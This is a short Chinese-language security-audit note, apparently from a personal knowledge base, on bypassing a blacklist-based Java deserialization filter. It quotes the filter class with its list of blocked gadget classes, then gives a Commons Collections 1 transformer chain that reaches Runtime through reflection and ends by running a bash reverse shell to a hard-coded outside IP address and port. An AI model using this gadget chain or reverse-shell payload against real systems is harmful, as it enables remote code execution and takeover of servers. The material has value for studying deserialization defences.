---
title: "审计经验"
slug: ztc9kq8561hve2b0
doc_id: 266185450
category: "资源集合"
path: "资源集合"
created: 2026-04-17 03:26
updated: 2026-05-05 03:34
words: 1561
yuque: https://www.yuque.com/jiangyueshi-xoot8/eptvim/ztc9kq8561hve2b0
---
# 依赖分析








# Bypass
## 黑名单绕过
### Runtime
```java
public class SafeObjectInputStream extends ObjectInputStream {
   private static final String[] blacklist = new String[]{"java.lang.Runtime", "java.lang.ProcessBuilder", "com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl", "java.security.SignedObject", "com.sun.org.apache.xalan.internal.xsltc.runtime.AbstractTranslet", "javax.management.remote.rmi.RMIConnector"};

   public SafeObjectInputStream(InputStream inputStream) throws IOException {
      super(inputStream);
   }

   protected Class resolveClass(ObjectStreamClass desc) throws IOException, ClassNotFoundException {
      String className = desc.getName();
      String[] var4 = blacklist;
      int var5 = var4.length;

      for(int var6 = 0; var6 < var5; ++var6) {
         String forbiddenPackage = var4[var6];
         if (className.startsWith(forbiddenPackage)) {
            throw new InvalidClassException("Unauthorized deserialization attempt", className);
         }
      }

      return super.resolveClass(desc);
   }
}

```

可以通过反射去绕过黑名单对Runtime的限制，并且黑名单没有限制cc1链的依赖

```java
Transformer[] transformers = new Transformer[] {
        new ConstantTransformer(Class.class),
        new InvokerTransformer(
                "getMethod",
                new Class[]{String.class, Class[].class},
                new Object[]{"forName", new Class[]{String.class}}
        ),
        new InvokerTransformer(
                "invoke",
                new Class[]{Object.class, Object[].class},
                new Object[]{null, new String[]{"java.lang.Runtime"}}
        ),
        new InvokerTransformer(
                "getMethod",
                new Class[]{String.class, Class[].class},
                new Object[]{"getRuntime",null}
        ),
        new InvokerTransformer(
                "invoke",
                new Class[]{Object.class, Object[].class},
                new Object[]{null, null}
        ),
        new InvokerTransformer(
                "exec",
                new Class[]{String[].class},
                new Object[]{new String[] {"/bin/bash", "-c", "bash -i >& /dev/tcp/156.239.24.42/9876 0>&1"}}
        )
};
```
